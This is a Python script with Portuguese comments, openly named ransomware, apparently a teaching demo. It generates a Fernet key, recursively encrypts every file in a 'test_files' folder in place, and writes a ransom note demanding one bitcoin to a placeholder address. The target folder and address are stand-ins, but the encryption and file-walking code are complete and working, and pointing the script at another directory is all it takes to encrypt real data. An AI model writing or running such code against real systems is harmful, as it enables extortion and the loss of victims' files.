from cryptography.fernet import Fernet
import os

#1. Gerando uma chave de criptografia

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_arquivo:
        chave_arquivo.write(chave)

#2. Carregando a chave de criptografia

def carregar_chave():
    return open("chave.key", "rb").read()

#3. Criptografando arquivos

def criptografar_arquivo(caminho_arquivo, chave):
    fernet = Fernet(chave)
    with open(caminho_arquivo, "rb") as arquivo:
        dados = arquivo.read()
    dados_criptografados = fernet.encrypt(dados)
    with open(caminho_arquivo, "wb") as arquivo:
        arquivo.write(dados_criptografados)

#4. Encontrando arquivos para criptografar

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome!= "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

#5. Mensagem de resgate

def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Enviar 1 bitcoin para o endereço XYZ e enviar o comprovante!\n")
        f.write("Depois disso enviar a chave para recuperar seus dados!\n")

#6. Execução principal

def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware: Todos os arquivos foram criptografados com sucesso!")

if __name__ == "__main__":
    main()
